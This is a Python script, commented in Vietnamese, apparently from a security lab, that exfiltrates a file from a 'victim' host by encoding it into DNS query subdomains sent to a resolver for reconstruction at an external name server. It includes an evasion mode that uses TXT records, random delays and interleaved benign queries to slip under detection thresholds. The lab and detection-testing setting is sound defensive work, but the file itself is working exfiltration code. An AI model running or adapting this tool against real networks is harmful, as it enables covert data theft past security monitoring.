#!/usr/bin/env python3
"""Kenh 2 - DNS Tunneling exfiltration (chay tren Victim).

Nhet du lieu vao nhan con cua ten truy van roi gui toi resolver noi bo (tren
Gateway). Resolver forward toi authoritative NS cua ben nhan (zone tunnel.lab),
noi script lab/external/dns/reconstruct_dns.py tai dung du lieu & so SHA-256.

  baseline : truy van lien tiep, khong ngat, dung ban ghi A.
  evasion  : dung ban ghi TXT, them jitter ngau nhien, xen truy van hop le.

Ten truy van (khop reconstruct_dns.py):  <seq>.<chunk>.<session>.<zone>
Chi dung thu vien chuan cua Python (socket) - khong can dnspython.
"""
import argparse
import hashlib
import os
import random
import socket
import struct
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "common"))
from exfil_lib import read_payload, dns_qnames, jitter, new_session, load_env  # noqa: E402

QTYPE = {"A": 1, "TXT": 16}


def build_query(qname: str, qtype: int) -> bytes:
    """Dong goi mot ban tin DNS query tieu chuan (RFC 1035)."""
    tid = random.randint(0, 0xFFFF)
    header = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0)  # RD=1, 1 question
    qname_bytes = b"".join(
        bytes([len(lbl)]) + lbl.encode("ascii")
        for lbl in qname.rstrip(".").split(".")
    ) + b"\x00"
    question = qname_bytes + struct.pack(">HH", qtype, 1)  # qtype, IN
    return header + question


def send_query(sock: socket.socket, resolver: str, qname: str, qtype: int,
               timeout: float = 3.0) -> bool:
    """Gui mot truy van, cho phan hoi (co the bi RPZ tra NXDOMAIN o che do block)."""
    pkt = build_query(qname, qtype)
    try:
        sock.sendto(pkt, (resolver, 53))
        sock.settimeout(timeout)
        sock.recvfrom(4096)
        return True
    except socket.timeout:
        return False
    except OSError:
        return False


def main():
    env = load_env()
    ap = argparse.ArgumentParser()
    ap.add_argument("variant", choices=["baseline", "evasion"])
    ap.add_argument("--resolver", default=env.get("RESOLVER_IP", "10.10.10.1"))
    ap.add_argument("--zone", default=env.get("TUNNEL_ZONE", "tunnel.lab"))
    ap.add_argument("--label-len", type=int, default=50)
    ap.add_argument("--max-bytes", type=int, default=int(env.get("DNS_MAX_BYTES", "0")),
                    help="chi exfil toi da N byte dau cua payload (0 = khong gioi han). "
                         "1MB qua DNS = ~33k truy van nen can gioi han de kha thi.")
    args = ap.parse_args()

    data = read_payload()
    if args.max_bytes and len(data) > args.max_bytes:
        print(f"[dns] gioi han payload: {len(data)} -> {args.max_bytes} byte (DNS_MAX_BYTES)")
        data = data[:args.max_bytes]
    # Hash cua phan THUC SU gui (co the da cap) - dung de doi chieu voi reconstruct_dns.py,
    # KHONG dung manifest.sha256 (hash cua nguyen payload) khi da gioi han.
    sent_hash = hashlib.sha256(data).hexdigest()
    session = new_session("dns")
    qtype = QTYPE["TXT"] if args.variant == "evasion" else QTYPE["A"]
    # Domain hop le (co trong whitelist) de xen vao o bien the evasion.
    benign = (env.get("WHITELIST_DOMAINS", "lab.internal").split(",")[0]).strip()

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sent = answered = 0
    for seq, qname in dns_qnames(data, session, args.zone, args.label_len):
        ok = send_query(sock, args.resolver, qname, qtype)
        sent += 1
        answered += 1 if ok else 0
        if seq < 3 or seq % 25 == 0:
            print(f"[dns] seq={seq} qtype={args.variant and ('TXT' if qtype==16 else 'A')} "
                  f"len={len(qname)} answered={ok} qname={qname[:60]}...")
        if args.variant == "evasion":
            # Xen mot truy van hop le roi nghi ngau nhien (ne nguong tan suat).
            send_query(sock, args.resolver, benign, QTYPE["A"])
        jitter(args.variant)
    sock.close()

    print(f"[dns] session={session} variant={args.variant} "
          f"da gui {sent} truy van ({answered} co phan hoi); zone={args.zone}")
    print(f"[dns] sha256(du lieu da gui, {len(data)}B)={sent_hash}  "
          f"<- so khop voi output cua reconstruct_dns.py")
    print(f"[dns] Tai dung o External:  python3 lab/external/dns/reconstruct_dns.py "
          f"/var/log/named/query.log --zone {args.zone}")


if __name__ == "__main__":
    main()
